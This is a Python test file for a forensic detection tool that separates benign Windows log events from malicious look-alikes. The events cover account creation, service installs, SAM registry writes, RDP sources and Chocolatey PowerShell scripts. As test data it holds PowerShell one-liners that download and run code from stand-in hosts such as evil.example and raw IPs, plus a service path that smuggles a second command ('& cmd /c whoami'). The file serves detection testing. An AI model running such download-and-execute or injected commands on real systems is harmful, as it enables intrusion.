"""False alarms found on real Windows 10 logs (DFIR Artifact Museum), each paired
with the look-alike that must still be reported."""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone

from dfir_reporter.detections.engine import DetectionConfig, run_all_detections
from dfir_reporter.detections.rules import _is_unusual_rdp_source
from dfir_reporter.models import Severity, TimelineEvent

WHEN = datetime(2020, 8, 7, 18, 40, tzinfo=timezone.utc)
CHOCO_BOOTSTRAP = (
    "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::"
    "SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex "
    "((New-Object System.Net.WebClient).DownloadString('https://chocolatey.org/install.ps1'))")
HELPER = (r"C:\ProgramData\chocolatey\helpers\functions"
          r"\Start-ChocolateyProcessAsAdmin.ps1")
HELPER_TEXT = ("# https://github.com/chocolatey/chocolatey\r\n$psArgs = \"-NoProfile "
               "-ExecutionPolicy Bypass -EncodedCommand $encoded\"")


def _event(event_id: int, channel: str, data: dict[str, str], path: str | None = None,
           description: str = "") -> TimelineEvent:
    payload = json.dumps({"EventData": {"Data": [
        {"@Name": k, "#text": v} for k, v in data.items()]}})
    return TimelineEvent(
        timestamp=WHEN, timestamp_type="generated", source_artifact="EventLog",
        host="DESKTOP-1", event_type="x", event_id=event_id, user=None, source_host=None,
        path=path, description=description, severity=Severity.MEDIUM,
        raw={"Payload": payload, "Channel": channel})


def _ps(text: str, path: str = "") -> TimelineEvent:
    return _event(4104, "Microsoft-Windows-PowerShell/Operational",
                  {"ScriptBlockText": text, "Path": path, "ScriptBlockId": "x"})


def _findings(events: list[TimelineEvent], technique: str):
    return [f for f in run_all_detections(events, DetectionConfig(lang="en"))
            if technique in f.mitre_techniques and f.source_engine != "correlation"]


DOM = "S-1-5-21-1402826787-2759305201-2932496751"
SYSTEM = {"SubjectUserSid": "S-1-5-18", "SubjectUserName": "WIN-VR474TJ38H3$"}


def _create(name: str, rid: int, subject: dict[str, str] = SYSTEM,
            dom: str = DOM) -> TimelineEvent:
    return _event(4720, "Security", {**subject, "TargetUserName": name,
                                     "TargetSid": f"{dom}-{rid}"})


def _admin_add(rid: int, subject: dict[str, str] = SYSTEM, dom: str = DOM) -> TimelineEvent:
    return _event(4732, "Security", {**subject, "TargetUserName": "Administrators",
                                     "TargetSid": "S-1-5-32-544", "MemberSid": f"{dom}-{rid}"})


def _account_findings(events: list[TimelineEvent]):
    return [f for f in run_all_detections(events, DetectionConfig(lang="en"))
            if f.mitre_techniques == ["T1136", "T1098"]]


def test_windows_setup_first_user_is_informational() -> None:
    """A clean install (evtx-baseline win10-client): SYSTEM creates defaultuser0
    (RID 1000), then the first user (RID 1001), and adds both to Administrators."""
    findings = _account_findings([_create("defaultuser0", 1000), _admin_add(1000),
                                  _create("user", 1001), _admin_add(1001)])
    assert len(findings) == 1
    assert findings[0].benign_reason and "user" in findings[0].benign_reason
    assert findings[0].severity is Severity.INFO


def test_clean_install_accounts_raise_nothing_with_bundled_sigma() -> None:
    """With the bundled Sigma rules too: WDAGUtilityAccount (RID 504) and the
    setup accounts leave only informational findings; a 2nd admin stays real."""
    from dfir_reporter import workflow

    install = [_create("WDAGUtilityAccount", 504), _create("defaultuser0", 1000),
               _admin_add(1000), _create("user", 1001), _admin_add(1001)]
    findings = workflow.run_detections(install, lang="en").findings
    assert findings and all(f.benign_reason for f in findings)

    later = [_create("svc", 1002), _admin_add(1002)]
    findings = workflow.run_detections(install + later, lang="en").findings
    assert any(not f.benign_reason and f.severity is Severity.HIGH for f in findings)


def test_accounts_not_made_by_windows_setup_stay_high() -> None:
    """A person creates the admin; a later SYSTEM-made admin (next RID taken);
    no defaultuser0; a SID from another machine; a second admin next to setup's."""
    admin = {"SubjectUserSid": f"{DOM}-1001", "SubjectUserName": "user"}
    other = "S-1-5-21-1-2-3"
    cases = [
        [_create("defaultuser0", 1000), _create("backdoor", 1001, admin), _admin_add(1001, admin)],
        [_create("defaultuser0", 1000), _create("user", 1001), _create("svc", 1002),
         _admin_add(1002)],
        [_create("user", 1001), _admin_add(1001)],
        [_create("defaultuser0", 1000), _create("user", 1001, dom=other),
         _admin_add(1001, dom=other)],
        [_create("defaultuser0", 1000), _create("user", 1001), _admin_add(1001),
         _create("svc", 1002), _admin_add(1002)],
    ]
    for events in cases:
        findings = _account_findings(events)
        assert len(findings) == 1, events
        assert not findings[0].benign_reason and findings[0].severity is Severity.HIGH


def _svc4697(name: str, path: str, kind: str = "0xe0") -> TimelineEvent:
    from dfir_reporter.parsers.evtx_parser import _row_to_event

    payload = json.dumps({"EventData": {"Data": [
        {"@Name": "SubjectUserSid", "#text": "S-1-5-18"},
        {"@Name": "ServiceName", "#text": name},
        {"@Name": "ServiceFileName", "#text": path},
        {"@Name": "ServiceType", "#text": kind}]}})
    return _row_to_event({"TimeCreated": "2022-03-01 16:42:08", "EventId": "4697",
                          "Channel": "Security", "Computer": "SRV", "Payload": payload}, "en")


def _service_split(events: list[TimelineEvent]):
    findings = _findings(events, "T1543.003")
    info = [e for f in findings if f.benign_reason for e in f.supporting_events]
    real = [e for f in findings if not f.benign_reason for e in f.supporting_events]
    return info, real


def test_4697_path_is_read_and_windows_service_copies_are_routine() -> None:
    """Windows Server 2022: per-user service copies at logon, Defender's driver."""
    routine = [
        _svc4697("CDPUserSvc_340dbd", r"C:\Windows\system32\svchost.exe -k UnistackSvcGroup"),
        _svc4697("cbdhsvc_340dbd", r"C:\Windows\system32\svchost.exe -k ClipboardSvcGroup -p"),
        _svc4697("CredentialEnrollmentManagerUserSvc_340dbd",
                 r"C:\Windows\system32\CredentialEnrollmentManager.exe", "0xd0"),
        _svc4697("MpKsl6680716f", r"C:\ProgramData\Microsoft\Windows Defender\Definition "
                 r"Updates\{1A2B}\MpKslDrv.sys", "0x1"),
    ]
    assert routine[0].path.endswith("UnistackSvcGroup")
    bad = [
        _svc4697("evil_1234", r"C:\Windows\system32\svchost.exe -k netsvcs", "0x10"),
        _svc4697("Updater", r"C:\Windows\system32\svchost.exe -k UnistackSvcGroup"),
        _svc4697("CredSvc_340dbd", r"C:\Windows\system32\payload.exe", "0xd0"),
        _svc4697("x_1234", r"C:\Windows\system32\cmd.exe /c whoami", "0xe0"),
    ]
    info, real = _service_split(routine + bad)
    assert sorted(map(id, info)) == sorted(map(id, routine))
    assert sorted(map(id, real)) == sorted(map(id, bad))


def test_user_folder_as_an_argument_is_data_but_a_program_there_is_not() -> None:
    zoom = _event(7045, "System", {"ServiceName": "Zoom Sharing Service"},
                  path=r'"C:\Program Files\Common Files\Zoom\Support\CptService.exe" '
                       r'-user_path "C:\Users\user\AppData\Roaming\Zoom"')
    bad = [
        _event(7045, "System", {"ServiceName": "a"},
               path=r'"C:\Program Files\x\host.exe" C:\Users\Public\p.dll'),
        _event(7045, "System", {"ServiceName": "b"},
               path=r'"C:\Users\Public\Program Files\x.exe"'),
        _event(7045, "System", {"ServiceName": "c"},
               path=r"C:\Program Files\x\host.exe -load C:\Windows\Temp\s.ps1"),
        _event(7045, "System", {"ServiceName": "DbxSvc"},
               path=r"%SystemRoot%\system32\DbxSvc.exe"),
    ]
    info, real = _service_split([zoom] + bad)
    assert info == [zoom]
    assert sorted(map(id, real)) == sorted(map(id, bad))


LSASS = r"C:\Windows\system32\lsass.exe"
ADMINS_C = r"HKLM\SAM\SAM\Domains\Builtin\Aliases\00000220\C"


def _sam(eid: int, key: str, utc: str, image: str = LSASS) -> TimelineEvent:
    """Sysmon registry event; logged 15 s after it happened, as on the real DC."""
    event = _event(eid, "Microsoft-Windows-Sysmon/Operational",
                   {"EventType": "CreateKey" if eid == 12 else "SetValue", "UtcTime": utc,
                    "Image": image, "TargetObject": key, "Details": "Binary Data"})
    event.timestamp = datetime.fromisoformat(utc[:19]).replace(
        tzinfo=timezone.utc) + timedelta(seconds=15)
    return event


def _sam_admin_findings(events: list[TimelineEvent]):
    return [f for f in run_all_detections(events, DetectionConfig(lang="en"))
            if "Administrators membership" in f.title]


def test_sam_initialisation_is_not_an_administrators_change() -> None:
    """evtx-baseline win2022-ad: lsass creates the whole SAM tree, root key first,
    in one millisecond; the Administrators value is written with it."""
    init = [_sam(12, r"HKLM\SAM\SAM", "2022-04-07 08:14:29.567"),
            _sam(13, ADMINS_C, "2022-04-07 08:14:29.567")]
    assert not _sam_admin_findings(init)


def test_sam_administrators_changes_outside_initialisation_stay() -> None:
    """Later by lsass, by another program at the same moment, or no root key."""
    for events in (
        [_sam(12, r"HKLM\SAM\SAM", "2022-04-07 08:14:29.567"),
         _sam(13, ADMINS_C, "2022-04-07 09:30:00.000")],
        [_sam(12, r"HKLM\SAM\SAM", "2022-04-07 08:14:29.567"),
         _sam(13, ADMINS_C, "2022-04-07 08:14:29.600", image=r"C:\Windows\regedit.exe")],
        [_sam(12, r"HKLM\SAM\SAM\Domains", "2022-04-07 08:14:29.567"),
         _sam(13, ADMINS_C, "2022-04-07 08:14:29.567")],
    ):
        assert len(_sam_admin_findings(events)) == 1, events


def test_rdp_without_a_source_address_is_not_an_unusual_source() -> None:
    config = DetectionConfig()
    for addr in ("0.0.0.0", "::", "127.0.0.1", "::1", "169.254.10.2"):
        assert not _is_unusual_rdp_source(addr, config), addr
    assert _is_unusual_rdp_source("8.8.8.8", config)
    assert not _is_unusual_rdp_source("10.1.2.3", config)


def test_print_services_are_routine_but_other_svchost_groups_are_not() -> None:
    spooler = _event(7045, "System", {"ServiceName": "PrintNotify"},
                     path=r"%SystemRoot%\system32\svchost.exe -k print")
    netsvcs = _event(7045, "System", {"ServiceName": "evilsvc"},
                     path=r"%SystemRoot%\system32\svchost.exe -k netsvcs")
    tail = _event(7045, "System", {"ServiceName": "x"},
                  path=r"%SystemRoot%\system32\svchost.exe -k print & cmd /c whoami")
    findings = _findings([spooler, netsvcs, tail], "T1543.003")
    info = [f for f in findings if f.benign_reason]
    real = [f for f in findings if not f.benign_reason]
    assert len(info) == 1 and info[0].supporting_events == [spooler]
    assert len(real) == 1 and real[0].supporting_events == [netsvcs, tail]


def test_chocolatey_install_scripts_are_informational() -> None:
    events = [_ps(CHOCO_BOOTSTRAP), _ps(HELPER_TEXT, HELPER)]
    findings = _findings(events, "T1059.001")
    assert len(findings) == 1
    assert findings[0].benign_reason and findings[0].severity is Severity.INFO
    assert len(findings[0].supporting_events) == 2


def test_chocolatey_look_alikes_stay_high() -> None:
    """Same one-liner from another site, Chocolatey's address in a lookalike host,
    an extra download, a helper name outside Chocolatey's folder, another keyword."""
    bad = [
        _ps(CHOCO_BOOTSTRAP.replace("chocolatey.org", "evil.example")),
        _ps(CHOCO_BOOTSTRAP.replace("chocolatey.org", "chocolatey.org.evil.example")),
        _ps(CHOCO_BOOTSTRAP + "; iex ((New-Object System.Net.WebClient).DownloadString("
            "'http://10.0.0.5/a.ps1'))"),
        _ps(HELPER_TEXT, r"C:\Users\Public\chocolatey\helpers\x.ps1"),
        _ps(CHOCO_BOOTSTRAP + "; [Convert]::FromBase64String($p)"),
    ]
    findings = _findings(bad, "T1059.001")
    assert not any(f.benign_reason for f in findings)
    assert sum(len(f.supporting_events) for f in findings) == len(bad)
    assert all(f.severity is Severity.HIGH for f in findings)


def test_bundled_sigma_does_not_re_raise_explained_chocolatey_blocks() -> None:
    """The bundled Sigma flags rule fires on the same blocks; with every one of
    them explained, it folds into the informational finding. A real download
    next to them still comes out HIGH."""
    from dfir_reporter import workflow

    choco = [_ps(CHOCO_BOOTSTRAP), _ps(HELPER_TEXT, HELPER)]
    findings = [f for f in workflow.run_detections(choco, lang="en").findings
                if "T1059.001" in f.mitre_techniques]
    assert findings and all(f.benign_reason for f in findings)

    real = _ps("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/x')")
    findings = workflow.run_detections(choco + [real], lang="en").findings
    assert any(real in f.supporting_events and f.severity is Severity.HIGH
               and not f.benign_reason for f in findings)


def test_chocolatey_split_keeps_the_real_block_high() -> None:
    real = _ps("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/x')")
    findings = _findings([_ps(CHOCO_BOOTSTRAP), real], "T1059.001")
    high = [f for f in findings if not f.benign_reason]
    assert len(high) == 1 and high[0].supporting_events == [real]
    assert high[0].severity is Severity.HIGH
